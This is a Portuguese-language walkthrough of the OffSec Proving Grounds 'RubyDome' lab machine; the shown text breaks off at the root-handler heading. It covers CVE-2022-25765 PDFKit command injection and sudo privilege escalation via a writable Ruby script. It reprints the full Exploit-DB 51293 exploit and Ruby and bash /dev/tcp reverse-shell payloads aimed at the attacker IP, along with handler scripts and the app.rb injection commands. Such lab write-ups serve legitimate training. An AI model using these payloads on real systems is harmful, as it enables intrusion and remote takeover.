---
tags: [offsec, walkthrough, pdfkit, CVE-2022-25765, ruby, sinatra, sudo-privesc, RCE]
alvo: 192.168.134.22
atacante: 192.168.45.205
servico: RubyDome HTML-to-PDF (WEBrick/Ruby — porta 3000)
cve: CVE-2022-25765
nivel: Introdutório-Intermediário
status: comprometida (root)
local_txt: 49678258ec5280f478ae48d0b5e14673
proof_txt: b3ce7454bd80ab8f1a54c51273c150d4
---

# RubyDome — 192.168.134.22

> **CVE-2022-25765 (PDFKit RCE) → Sudo Misconfiguration → Root**
>
> Máquina OffSec Proving Grounds com foco em enumeração web, exploração de RCE
> em gem Ruby e escalação de privilégios por abuso de permissão `sudo NOPASSWD`.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`51293.py`, `interact.py`, `interact2.py`, `interact_root.py`, `interact_sudo.py`).

---

## Índice

1. [Como Pensar — Cadeia de Ataque](#1-como-pensar--cadeia-de-ataque)
2. [Pré-requisitos](#2-pré-requisitos)
3. [Fase 1 — Reconhecimento (Nmap)](#3-fase-1--reconhecimento-nmap)
4. [Fase 2 — Enumeração Web](#4-fase-2--enumeração-web)
5. [Fase 3 — Identificação do Exploit](#5-fase-3--identificação-do-exploit)
6. [Fase 4 — Exploração CVE-2022-25765 (RCE → Shell como andrew)](#6-fase-4--exploração-cve-2022-25765-rce--shell-como-andrew)
   - [4.1 Como funciona o CVE-2022-25765](#41-como-funciona-o-cve-2022-25765)
   - [4.2 Script de exploit (51293.py)](#42-script-de-exploit-51293py)
   - [4.3 Handler Python para captura de saída](#43-handler-python-para-captura-de-saída)
   - [4.4 Disparando o exploit](#44-disparando-o-exploit)
7. [Fase 5 — Enumeração Pós-Exploração (andrew)](#7-fase-5--enumeração-pós-exploração-andrew)
8. [Fase 6 — Escalação de Privilégios (andrew → root)](#8-fase-6--escalação-de-privilégios-andrew--root)
   - [6.1 Por que o sudo é explorável](#61-por-que-o-sudo-é-explorável)
   - [6.2 Injeção de payload em app.rb](#62-injeção-de-payload-em-apprb)
   - [6.3 Execução com sudo e root shell](#63-execução-com-sudo-e-root-shell)
9. [Troubleshooting — O que não funcionou de primeira](#9-troubleshooting--o-que-não-funcionou-de-primeira)
10. [Cadeia de Exploração Resumida](#10-cadeia-de-exploração-resumida)
11. [Tabela Causa-Raiz e Correção](#11-tabela-causa-raiz-e-correção)
12. [Checklist Final — O Que Sempre Observar](#12-checklist-final--o-que-sempre-observar)
13. [Glossário](#13-glossário)

---

## 1. Como Pensar — Cadeia de Ataque

Antes de qualquer comando, é útil entender o mapa mental completo. Assim cada passo tem contexto, não parece arbitrário.

```
[Atacante 192.168.45.205]
         │
         ▼
   Nmap: porta 3000
   → WEBrick / Ruby → app web "HTML to PDF"
         │
         ▼
   App recebe URL → passa pra PDFKit → PDFKit passa pra wkhtmltopdf
   ↑ AQUI está o bug: URL não é sanitizada antes de ir pro shell
         │
         ▼
   CVE-2022-25765: injetar comando via backtick na URL
   → shell como `andrew` (usuário que roda a app)
         │
         ▼
   sudo -l → andrew pode rodar com root:
   sudo /usr/bin/ruby /home/andrew/app/app.rb
         │
         ▼
   andrew tem permissão de ESCRITA no app.rb
   → injetar system("reverse shell") no início do arquivo
         │
         ▼
   sudo /usr/bin/ruby /home/andrew/app/app.rb
   → Ruby executa system() como root
   → shell root
```

**A lógica em duas frases:** a app converte HTML para PDF sem validar a URL recebida, o que permite injeção de comando no nível do shell. Uma vez com shell como `andrew`, o sudo permite rodar um arquivo Ruby que o próprio usuário pode modificar — combinação clássica de má configuração.

---

## 2. Pré-requisitos

| Item | Valor / Observação |
|---|---|
| IP alvo | `192.168.134.22` |
| IP atacante (tun0) | `192.168.45.205` — verificar com `ip addr show tun0 \| grep "inet "` |
| Ferramentas necessárias | `nmap`, `curl`, `whatweb`, `searchsploit`, `python3`, `nc` (netcat) |
| Python libs | `requests` (`pip3 install requests`) |
| Exploit | `searchsploit pdfkit` → arquivo `ruby/local/51293.py` (ID Exploit-DB: 51293) |
| Convenção OffSec | Flags em `local.txt` (usuário) e `proof.txt` (root), não `user.txt`/`root.txt` |
| Portas do listener | 4457 (shell andrew), 4458 (modificação de app.rb), 4459 (shell root) — qualquer porta livre serve |

---

## 3. Fase 1 — Reconhecimento (Nmap)

### Etapa 1 — Descoberta de portas abertas

**Objetivo:** mapear rapidamente todas as portas TCP abertas sem gastar tempo em fingerprinting. Parâmetros agressivos são adequados em ambientes de lab.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.134.22
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia todas as 65535 portas TCP | Evitar perder serviços em portas não-padrão (como a 3000 desta máquina) |
| `--open` | Exibe apenas portas com estado `open` | Filtra o ruído de portas `filtered`/`closed` |
| `-T5` | Agressividade de timing máxima | Labs de range têm latência estável — sem risco de falso-negativo |
| `--min-rate=5000` | Mínimo de 5000 pacotes/segundo | Acelera o scan de 65535 portas |
| `-Pn` | Não faz ping antes do scan | Muitos hosts de lab bloqueiam ICMP — sem `-Pn` o nmap descarta o host |
| `-n` | Não resolve DNS | Elimina latência de lookup reverso que não agrega nada em IPs de lab |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-12 17:33 -0400
Nmap scan report for 192.168.134.22
Host is up (0.15s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 15.49 seconds
```

**O que observar:** duas portas — SSH na 22 (acesso remoto padrão) e algo na 3000. O nmap identificou erroneamente como `ppp` por não fazer fingerprinting nesta etapa; isso é normal. O serviço real na 3000 será revelado na etapa 2.

---

### Etapa 2 — Detalhamento dos serviços nas portas encontradas

**Objetivo:** descobrir versão e software exatos de cada serviço. A versão é o que leva ao CVE correto.

```bash
nmap -p22,3000 -sC -sV -oN /tmp/nmap_192.168.134.22.txt 192.168.134.22
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,3000` | Escaneia apenas essas duas portas | Portas reais obtidas na etapa 1 — não usar variáveis, valores hardcoded são copy-paste-ready |
| `-sC` | Roda scripts NSE padrão do nmap | Extrai informações extras: `http-title`, cabeçalhos, certificados |
| `-sV` | Detecta versão do serviço | Versão exata é o que mapeia para um CVE |
| `-oN /tmp/nmap_192.168.134.22.txt` | Salva saída em formato texto legível | Referência futura durante a exploração |

**Saída obtida:**

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b9:bc:8f:01:3f:85:5d:f9:5c:d9:fb:b6:15:a0:1e:74 (ECDSA)
|_  256 53:d9:7f:3d:22:8a:fd:57:98:fe:6b:1a:4c:ac:79:67 (ED25519)
3000/tcp open  http    WEBrick httpd 1.7.0 (Ruby 3.0.2 (2021-07-07))
|_http-title: RubyDome HTML to PDF
|_http-server-header: WEBrick/1.7.0 (Ruby/3.0.2/2021-07-07)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title: RubyDome HTML to PDF` → o nome da aplicação revela a funcionalidade: conversão de HTML para PDF. Isso imediatamente sugere o uso de uma biblioteca de renderização (wkhtmltopdf, puppeteer, pdfkit) — todas com histórico de vulnerabilidades de command injection.
- `WEBrick/1.7.0 (Ruby/3.0.2)` → servidor embutido do Ruby, típico de apps Sinatra ou Rails em modo de desenvolvimento. Não há proxy reverso (nginx/apache) na frente.
- OpenSSH 8.9p1 Ubuntu → kernel Ubuntu recente, sem CVEs triviais no SSH desta versão.

**Por que:** com o nome da app e o stack tecnológico confirmados (Ruby + conversão PDF), a próxima etapa é verificar qual gem Ruby está fazendo a conversão — e se há CVE para ela.

---

## 4. Fase 2 — Enumeração Web

### Cabeçalhos HTTP e fingerprint

**Objetivo:** confirmar o stack e detectar informações adicionais que o nmap pode ter perdido (cookies de sessão, frameworks, redirecionamentos para vhosts).

```bash
curl -sI http://192.168.134.22:3000
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Silencioso (sem barra de progresso) | Saída limpa para leitura |
| `-I` | Faz requisição HEAD (só headers) | Não baixa o corpo — rápido para fingerprint inicial |

**Saída obtida:**

```
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
Content-Length: 775
X-Xss-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Server: WEBrick/1.7.0 (Ruby/3.0.2/2021-07-07)
Date: Sun, 12 Jul 2026 21:34:21 GMT
Connection: Keep-Alive
```

**O que observar:** sem cookie de sessão, sem header `X-Powered-By` adicional. Sem redirecionamento para vhost — o app responde direto no IP. Confirma WEBrick/Ruby, sem camada adicional de proxy.

---

**Objetivo:** usar ferramenta com base de assinaturas para detectar frameworks e versões que o curl não expõe. O `whatweb` vai além dos cabeçalhos e analisa o HTML também.

```bash
whatweb http://192.168.134.22:3000
```

**Saída obtida:**

```
http://192.168.134.22:3000 [200 OK] Bootstrap[3.3.7], Country[RESERVED][ZZ],
HTTPServer[WEBrick/1.7.0 (Ruby/3.0.2/2021-07-07)], IP[192.168.134.22],
Ruby[3.0.2,WEBrick/1.7.0], Title[RubyDome HTML to PDF], X-Frame-Options[SAMEORIGIN],
X-XSS-Protection[1; mode=block]
```

**O que observar:** Bootstrap 3.3.7 — UI simples, nenhuma framework frontend complexa. Nenhuma informação extra além do que o nmap já mostrou. Sem versão do PDFKit no frontend.

---

### Inspecionando o HTML da aplicação

**Objetivo:** entender o comportamento exato da app — em particular o nome do campo do formulário que envia a URL. Isso é crítico para montar o payload correto.

```bash
curl -s http://192.168.134.22:3000
```

**Saída obtida:**

```html
<html>
  <head>
    <title>RubyDome HTML to PDF</title>
    <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/3.3.7/css/bootstrap.min.css">
  </head>
  <body>
    <div class="container">
      <div class="row">
        <div class="col-md-6 col-md-offset-3">
          <h1>RubyDome HTML to PDF</h1>
          <form action="/pdf" method="post">
            <div class="form-group">
              <label for="url">Enter the URL of the HTML page:</label>
              <input type="url" name="url" id="url" class="form-control" required>
            </div>
            <button type="submit" class="btn btn-primary">Convert to PDF</button>
          </form>
        </div>
      </div>
    </div>
  </body>
</html>
```

**O que observar — dois itens críticos:**

1. **`action="/pdf" method="post"`** → o endpoint é `POST /pdf`, não GET. Payloads de command injection precisam ir via POST.
2. **`name="url"`** → o parâmetro se chama `url`. É exatamente esse parâmetro que o exploit vai manipular. Se o nome fosse diferente (ex: `href`, `link`), o exploit padrão falharia.

**Por que:** exploits de PDFKit assumem o nome do parâmetro. Confirmar aqui evita falha silenciosa.

---

## 5. Fase 3 — Identificação do Exploit

**Objetivo:** verificar se existe exploit público para a gem pdfkit antes de tentar qualquer coisa manual. O searchsploit consulta a base local do Exploit-DB.

```bash
searchsploit pdfkit
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `pdfkit` | Termo de busca livre | Nome da gem Ruby — searchsploit busca por correspondência parcial |

**Saída obtida:**

```
---------------------------------------------- ---------------------------------
 Exploit Title                                |  Path
---------------------------------------------- ---------------------------------
pdfkit v0.8.7.2 - Command Injection           | ruby/local/51293.py
---------------------------------------------- ---------------------------------
```

**O que observar:** existe exploit público para `pdfkit v0.8.7.2 - Command Injection`, mapeado ao CVE-2022-25765. A versão instalada no alvo (identificada depois do shell) é `0.8.6` — versão mais antiga ainda dentro do intervalo vulnerável `>= 0.0.0, <= 0.8.7.2`.

**Por que:** ir direto ao searchsploit economiza tempo e confirma que o vetor é conhecido e documentado. Referência: https://www.exploit-db.com/exploits/51293

```bash
searchsploit -m 51293 -o /tmp/51293.py
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-m 51293` | Copia o exploit pelo ID para o diretório atual | Permite editar/executar sem sair do diretório de trabalho |
| `-o /tmp/51293.py` | Define o nome/caminho de destino | Organiza os arquivos de exploração em /tmp |

---

## 6. Fase 4 — Exploração CVE-2022-25765 (RCE → Shell como andrew)

### 4.1 Como funciona o CVE-2022-25765

**O conceito desde o zero:**

O PDFKit é uma gem Ruby que converte HTML para PDF usando o programa `wkhtmltopdf` por baixo. Quando você faz `PDFKit.new("http://exemplo.com").to_pdf`, o PDFKit constrói e executa um comando de shell assim:

```
wkhtmltopdf --quiet ... "http://exemplo.com" output.pdf
```

O bug: o PDFKit não sanitiza a URL antes de incluí-la na linha de comando. Se a URL contiver um espaço (`%20`) seguido de backticks (`` ` ``), o shell interpreta o conteúdo dos backticks como **subcomando** e o executa:

```
wkhtmltopdf --quiet ... "http:// `id`" output.pdf
```

O shell expande `` `id` `` → `uid=1001(andrew) gid=1001(andrew)` → e tenta usar isso como parte da URL do wkhtmltopdf. O wkhtmltopdf falha (daí o HTTP 500 que sempre recebemos), mas **o comando já foi executado**.

**Analogia:** é como se você passasse um endereço para um GPS e, no meio do endereço, colocasse uma instrução para o motorista. O GPS trava, mas o motorista já leu e executou a instrução.

**Por que o `%20` é necessário:** o PDFKit só expande variáveis de URL (como `%20`) quando o valor começa com `http://`. O espaço (`%20`) garante que os backticks não sejam parte da URL validada — eles ficam "soltos" no argumento de linha de comando onde o shell os interpreta.

**Versões afetadas:** pdfkit `>= 0.0.0, <= 0.8.7.2`
Referência NVD: https://nvd.nist.gov/vuln/detail/CVE-2022-25765

---

### 4.2 Script de exploit (51293.py)

O exploit copiado via `searchsploit -m 51293` tem o seguinte conteúdo completo:

```python
#!/usr/bin/env python3
# Exploit Title: pdfkit v0.8.7.2 - Command Injection
# Date: 02/23/2023
# Exploit Author: UNICORD (NicPWNs & Dev-Yeoj)
# Vendor Homepage: https://pdfkit.org/
# Software Link: https://github.com/pdfkit/pdfkit
# Version: 0.0.0-0.8.7.2
# Tested on: pdfkit 0.8.6
# CVE: CVE-2022–25765
# Source: https://github.com/UNICORDev/exploit-CVE-2022-25765

import time
import sys
import requests
from urllib.parse import quote

class color:
    red = '\033[91m'
    gold = '\033[93m'
    blue = '\033[36m'
    green = '\033[92m'
    no = '\033[0m'

def UNICORD_ASCII():
    print(rf"""
{color.red}        _ __,~~~{color.gold}/{color.red}_{color.no}        {color.blue}__  ___  _______________  ___  ___{color.no}
{color.red}    ,~~`( )_( )-\|       {color.blue}/ / / / |/ /  _/ ___/ __ \/ _ \/ _ \{color.no}
{color.red}        |/|  `--.       {color.blue}/ /_/ /    // // /__/ /_/ / , _/ // /{color.no}
{color.green}_V__v___{color.red}!{color.green}_{color.red}!{color.green}__{color.red}!{color.green}_____V____{color.blue}\____/_/|_/___/\___/\____/_/|_/____/{color.green}....{color.no}
    """)

def help():
    print(r"""UNICORD Exploit for CVE-2022–25765 (pdfkit) - Command Injection

Usage:
  python3 exploit-CVE-2022–25765.py -c <command>
  python3 exploit-CVE-2022–25765.py -s <local-IP> <local-port>
  python3 exploit-CVE-2022–25765.py -c <command> [-w <http://target.com/index.html> -p <parameter>]
  python3 exploit-CVE-2022–25765.py -s <local-IP> <local-port> [-w <http://target.com/index.html> -p <parameter>]
  python3 exploit-CVE-2022–25765.py -h
""")
    exit()

def loading(spins):
    def spinning_cursor():
        while True:
            for cursor in '|/-\\':
                yield cursor
    spinner = spinning_cursor()
    for _ in range(spins):
        sys.stdout.write(next(spinner))
        sys.stdout.flush()
        time.sleep(0.1)
        sys.stdout.write('\b')

def exploit(payload, exploitMode, postArg):
    UNICORD_ASCII()
    print(f"{color.blue}UNICORD: {color.red}Exploit for CVE-2022–25765 (pdfkit) - Command Injection{color.no}")
    loading(15)
    print(f"{color.blue}OPTIONS: {color.gold}{modes[exploitMode]}{color.no}")
    print(f"{color.blue}PAYLOAD: {color.gold}" + payload + f"{color.no}")

    if "web" in exploitMode:
        if exploitMode == "webcommand":
            print(f"{color.blue}WARNING: {color.gold}Wrap custom command in \"quotes\" if it has spaces.{color.no}")
        else:
            print(f"{color.blue}LOCALIP: {color.gold}{listenIP}:{listenPort}{color.no}")
            print(f"{color.blue}WARNING: {color.gold}Be sure to start a local listener. \"nc -lnvp {listenPort}\".{color.no}")
        print(f"{color.blue}WEBSITE: {color.gold}{website}{color.no}")
        print(f"{color.blue}POSTARG: {color.gold}{postArg}{color.no}")
        if "http" not in website:
            print(f"{color.blue}ERRORED: {color.red}Make sure website has schema!{color.no}")
            exit()
        postArg = postArg + "=" + quote(payload, safe="")
        try:
            response = requests.post(website, postArg)
        except:
            print(f"{color.blue}ERRORED: {color.red}Couldn't connect to website!{color.no}")
            exit()
        loading(15)
        print(f"{color.blue}EXPLOIT: {color.gold}Payload sent to website!{color.no}")
        loading(15)
        print(f"{color.blue}SUCCESS: {color.green}Exploit performed action.{color.no}")
    elif exploitMode == "command":
        print(f"{color.blue}WARNING: {color.gold}Wrap custom command in \"quotes\" if it has spaces.{color.no}")
        loading(15)
        print(f"{color.blue}EXPLOIT: {color.green}Copy the payload into a PDFKit.new().to_pdf function.{color.no}")
    elif exploitMode == "shell":
        print(f"{color.blue}LOCALIP: {color.gold}{listenIP}:{listenPort}{color.no}")
        print(f"{color.blue}WARNING: {color.gold}Be sure to start a local listener.{color.no}")
        loading(15)
        print(f"{color.blue}EXPLOIT: {color.green}Copy the payload into a PDFKit.new().to_pdf function.{color.no}")
    exit()

if __name__ == "__main__":
    args = ['-h', '-c', '-s', '-w', '-p']
    modes = {'command': 'Custom Command Mode',
             'shell': 'Reverse Shell Mode',
             'webcommand': 'Custom Command Send to Target Website Mode',
             'webshell': 'Reverse Shell Sent to Target Website Mode'}
    postArg = "url"

    if args[0] in sys.argv:
        help()
    elif args[1] in sys.argv and not args[2] in sys.argv:
        command = sys.argv[sys.argv.index(args[1]) + 1]
        payload = f"http://%20`{command}`"
        mode = "command"
    elif args[2] in sys.argv and not args[1] in sys.argv:
        listenIP = sys.argv[sys.argv.index(args[2]) + 1]
        listenPort = sys.argv[sys.argv.index(args[2]) + 2]
        payload = f"http://%20`ruby -rsocket -e'spawn(\"sh\",[:in,:out,:err]=>TCPSocket.new(\"{str(listenIP)}\",\"{str(listenPort)}\"))'`"
        mode = "shell"
    else:
        help()

    if args[3] in sys.argv and args[4] in sys.argv:
        website = sys.argv[sys.argv.index(args[3]) + 1]
        mode = "web" + mode
        postArg = sys.argv[sys.argv.index(args[4]) + 1]
    elif args[3] in sys.argv or args[4] in sys.argv:
        print(f"{color.blue}ERRORED: {color.red}Provide both -w and -p{color.no}")
        exit()

    exploit(payload, mode, postArg)
```

**O que este script faz em detalhe:**

Quando chamado com `-s <IP> <PORTA> -w <URL> -p <parametro>`, constrói o payload:

```
http://%20`ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("192.168.45.205","4457"))'`
```

Em seguida URL-encoda o payload inteiro com `quote(payload, safe="")` e envia via `POST /pdf` com `Content-Type: application/x-www-form-urlencoded`. Isso garante que os backticks cheguem ao servidor como `%60`, que o servidor decodifica antes de passar ao PDFKit, que passa ao shell.

**O que vai no campo HTTP:** o corpo da requisição POST fica assim (antes da codificação final do requests):
```
url=http%3A%2F%2F%2520%60ruby+-rsocket+-e%27spawn%28%22sh%22%2C%5B...%5D...%29%27%60
```
_(saída truncada — o trecho `%5B...%5D...%29` representa os argumentos Ruby completos `[:in,:out,:err]=>TCPSocket.new(...)` totalmente codificados, abreviados aqui para legibilidade)_

O servidor recebe, decodifica para `` http://%20`ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("192.168.45.205","4457"))'` `` e passa ao `PDFKit.new(url)` — que repassa ao `wkhtmltopdf` — que o shell interpreta, executando o bloco Ruby como subcomando.

---

### 4.3 Handler Python para captura de saída

> **Contexto de troubleshooting:** O `nc` padrão em modo background (`nc -lnvp PORTA &`) recebe a conexão, mas não permite enviar comandos interativamente neste ambiente. A solução foi criar handlers Python que abrem um socket, aguardam a conexão, enviam comandos e capturam a resposta. Ver [Seção 9](#9-troubleshooting--o-que-não-funcionou-de-primeira) para o detalhamento completo.

**Handler para enumeração (shell andrew) — `/tmp/interact.py`:**

```python
import socket
import time

HOST = '0.0.0.0'
PORT = 4457

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
s.settimeout(15)

print(f"[*] Listening on {PORT}...")
try:
    conn, addr = s.accept()
    print(f"[+] Connected from {addr}")
    conn.settimeout(5)

    commands = [
        'id\n',
        'whoami\n',
        'sudo -l\n',
        'find / -name "app.rb" 2>/dev/null\n',
        'cat /home/andrew/local.txt 2>/dev/null || cat /home/*/local.txt 2>/dev/null\n',
    ]

    output = ''
    for cmd in commands:
        conn.send(cmd.encode())
        time.sleep(2)
        try:
            data = b''
            while True:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        output += data.decode(errors='replace')

    print('[OUTPUT]')
    print(output)
    conn.close()
except Exception as e:
    print(f'Error: {e}')
s.close()
```

---

### 4.4 Disparando o exploit

**Passo 1 — Confirmar o IP do atacante na interface tun0:**

```bash
ip addr show tun0 | grep "inet "
```

**Saída obtida:**

```
inet 192.168.45.205/24 brd 192.168.45.255 scope global tun0
```

**Passo 2 — Iniciar o handler Python em background:**

```bash
python3 /tmp/interact.py &
```

**Passo 3 — Disparar o exploit 51293.py:**

```bash
python3 /tmp/51293.py -s 192.168.45.205 4457 -w http://192.168.134.22:3000/pdf -p url
```

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s 192.168.45.205 4457` | Modo reverse shell para IP/porta do atacante | IP tun0 obtido no passo anterior; porta deve estar escutando |
| `-w http://192.168.134.22:3000/pdf` | URL do endpoint vulnerável | É o `action` do formulário que encontramos no HTML |
| `-p url` | Nome do parâmetro POST | Nome do campo `<input name="url">` confirmado no HTML |

**Saída do exploit:**

```
UNICORD: Exploit for CVE-2022–25765 (pdfkit) - Command Injection
OPTIONS: Reverse Shell Sent to Target Website Mode
PAYLOAD: http://%20`ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("192.168.45.205","4457"))'`
LOCALIP: 192.168.45.205:4457
WEBSITE: http://192.168.134.22:3000/pdf
POSTARG: url
EXPLOIT: Payload sent to website!
SUCCESS: Exploit performed action.
```

**Nota sobre o HTTP 500:** o servidor retorna status 500 em toda exploração bem-sucedida. Isso é esperado — o `wkhtmltopdf` falha ao tentar processar a URL malformada, mas o subcomando já foi executado. Não confundir HTTP 500 com falha do exploit.

---

## 7. Fase 5 — Enumeração Pós-Exploração (andrew)

Os comandos a seguir foram enviados pelo handler Python após a conexão reversa do alvo.

**Saída completa capturada:**

```
uid=1001(andrew) gid=1001(andrew) groups=1001(andrew),27(sudo)
andrew
Matching Defaults entries for andrew on rubydome:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin,
    use_pty

User andrew may run the following commands on rubydome:
    (ALL) NOPASSWD: /usr/bin/ruby /home/andrew/app/app.rb
/home/andrew/app/app.rb
49678258ec5280f478ae48d0b5e14673
```

**O que observar em cada linha:**

| Linha | Significado |
|---|---|
| `uid=1001(andrew)` | Usuário de aplicação não-privilegiado — padrão para apps web |
| `groups=1001(andrew),27(sudo)` | andrew está no grupo `sudo`! Isso é incomum e sempre merece investigação |
| `(ALL) NOPASSWD: /usr/bin/ruby /home/andrew/app/app.rb` | andrew pode rodar **este arquivo específico** como root, sem senha |
| `/home/andrew/app/app.rb` | Caminho do arquivo — encontrado via `find / -name "app.rb" 2>/dev/null` |
| `49678258ec5280f478ae48d0b5e14673` | Flag `local.txt` — lida via `cat /home/*/local.txt` |

**Flag de usuário:** `49678258ec5280f478ae48d0b5e14673`

**Vetor de escalação identificado:** se andrew puder **escrever** no `app.rb`, pode injetar código arbitrário que será executado como root via sudo.

---

### Conteúdo do app.rb (antes da modificação)

Enviado pelo segundo handler Python via `cat /home/andrew/app/app.rb`:

```ruby
require 'pdfkit'
require 'sinatra'
set :bind, '0.0.0.0'
set :port, 3000
get '/' do
  <<-HTML
  <html>
    <head>
      <title>RubyDome HTML to PDF</title>
      <link rel="stylesheet" href="https://maxcdn.bootstrapcdn.com/bootstrap/3.3.7/css/bootstrap.min.css">
    </head>
    <body>
      <div class="container">
        <div class="row">
          <div class="col-md-6 col-md-offset-3">
            <h1>RubyDome HTML to PDF</h1>
            <form action="/pdf" method="post">
              <div class="form-group">
                <label for="url">Enter the URL of the HTML page:</label>
                <input type="url" name="url" id="url" class="form-control" required>
              </div>
              <button type="submit" class="btn btn-primary">Convert to PDF</button>
            </form>
          </div>
        </div>
      </div>
    </body>
  </html>
  HTML
end

post '/pdf' do
  url = params['url']
  kit = PDFKit.new(url)
  kit.to_file('page.pdf')
  send_file('page.pdf')
end
```

**O que observar:** `PDFKit.new(url)` recebe o parâmetro `url` diretamente sem nenhuma sanitização — exatamente a linha que torna o CVE-2022-25765 explorável. O arquivo é de propriedade de `andrew` (usuário atual), portanto modificável.

---

## 8. Fase 6 — Escalação de Privilégios (andrew → root)

### 6.1 Por que o sudo é explorável

A regra sudo encontrada é:
```
(ALL) NOPASSWD: /usr/bin/ruby /home/andrew/app/app.rb
```

Isso significa: "andrew pode rodar `/usr/bin/ruby` com argumento `/home/andrew/app/app.rb` como qualquer usuário, sem senha."

O ponto crítico que torna isso explorável: **o sudo restringe qual interpretador e qual arquivo são usados, mas não verifica o conteúdo do arquivo no momento da execução.** Se andrew puder modificar `/home/andrew/app/app.rb`, pode colocar qualquer código Ruby nele, que será executado como root quando o sudo for invocado.

---

### 6.2 Injeção de payload em app.rb

**Handler Python para modificação do arquivo — `/tmp/interact2.py`:**

```python
import socket
import time

HOST = '0.0.0.0'
PORT = 4458

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
s.settimeout(20)

print(f"[*] Listening on {PORT}...")
try:
    conn, addr = s.accept()
    print(f"[+] Connected from {addr}")
    conn.settimeout(5)

    commands = [
        # Lê o arquivo original
        'cat /home/andrew/app/app.rb\n',
        # Injeta system() no início do arquivo
        'echo \'system("bash -c \\"bash -i >& /dev/tcp/192.168.45.205/4459 0>&1\\"")\n\' '
        '| cat - /home/andrew/app/app.rb > /tmp/app_new.rb '
        '&& mv /tmp/app_new.rb /home/andrew/app/app.rb\n',
        # Confirma que a injeção ficou no início
        'head -5 /home/andrew/app/app.rb\n',
    ]

    output = ''
    for cmd in commands:
        print(f"[>] Sending: {cmd.strip()[:60]}")
        conn.send(cmd.encode())
        time.sleep(3)
        try:
            data = b''
            while True:
                chunk = conn.recv(4096)
                if not chunk:
                    break
                data += chunk
        except socket.timeout:
            pass
        output += data.decode(errors='replace')
        print(f"[<] Got {len(data)} bytes")

    print('[OUTPUT]')
    print(output)
    conn.close()
except Exception as e:
    print(f'Error: {e}')
s.close()
```

**Lógica do comando de injeção explicada:**

```bash
echo 'system("bash -c \"bash -i >& /dev/tcp/192.168.45.205/4459 0>&1\"")
' | cat - /home/andrew/app/app.rb > /tmp/app_new.rb && mv /tmp/app_new.rb /home/andrew/app/app.rb
```

| Parte | O que faz |
|---|---|
| `echo 'system(...)\n'` | Gera a linha de código Ruby com o reverse shell |
| `cat - /home/andrew/app/app.rb` | Concatena stdin (o echo) + o arquivo original — a linha nova fica NO INÍCIO |
| `> /tmp/app_new.rb` | Salva em arquivo temporário (não sobrescreve o original enquanto está sendo lido) |
| `&& mv /tmp/app_new.rb /home/andrew/app/app.rb` | Substitui o arquivo original pelo modificado |

> ⚠️ Este comando sobrescreve `/home/andrew/app/app.rb` no alvo. Operação irreversível sem o conteúdo original (registrado na seção anterior).

---

> **Alternativa mais simples — sobrescrever o arquivo inteiro (HackTricks: User Writable Script)**
>
> O HackTricks documenta este padrão em https://book.hacktricks.xyz/linux-hardening/privilege-escalation#sudo-user-writable-script
>
> Em vez de *prepender* com o pipeline `cat - orig > tmp && mv`, basta sobrescrever o `app.rb` inteiro com uma linha:
>
> ```bash
> echo "exec '/bin/bash -c \"bash -i >& /dev/tcp/192.168.45.205/4459 0>&1\"'" > /home/andrew/app/app.rb
> sudo /usr/bin/ruby /home/andrew/app/app.rb
> ```
>
> O resultado é idêntico — Ruby executa `exec` como root e abre o reverse shell. O comando é consideravelmente mais simples de digitar.
>
> **Por que não foi o caminho escolhido aqui:** o shell obtido via PDFKit era instável (sem PTY, sem job control). Sobrescrever o arquivo com `>` destrói o original permanentemente; se o processo Ruby travasse no meio, a aplicação pararia e perderíamos a superfície de ataque para obter novos shells. O pipeline `cat - orig > tmp && mv` preserva o arquivo original até a substituição ser concluída com sucesso, reduzindo o risco em sessões instáveis.
>
> **Nota sobre GTFOBins:** a entrada `ruby #sudo` do GTFOBins (https://gtfobins.github.io/gtfobins/ruby/#sudo) sugere `sudo ruby -e 'exec "/bin/sh"'`, mas **não se aplica aqui** porque a regra sudoers especifica um arquivo obrigatório como argumento — qualquer sintaxe diferente de `sudo /usr/bin/ruby /home/andrew/app/app.rb` é bloqueada pelo sudoers. A técnica aplicável é a do HackTricks (script modificável), não a do GTFOBins (argumento `-e`).

---

**Saída do `head -5` confirmando a injeção:**

```
system("bash -c \"bash -i >& /dev/tcp/192.168.45.205/4459 0>&1\"")

require 'pdfkit'
require 'sinatra'
set :bind, '0.0.0.0'
```

A linha `system(...)` está na primeira linha do arquivo. Quando o Ruby carregar este script, executará o `system()` imediatamente, antes de qualquer outra linha.

---

### 6.3 Execução com sudo e root shell

**Handler Python para o shell root — `/tmp/interact_root.py`:**

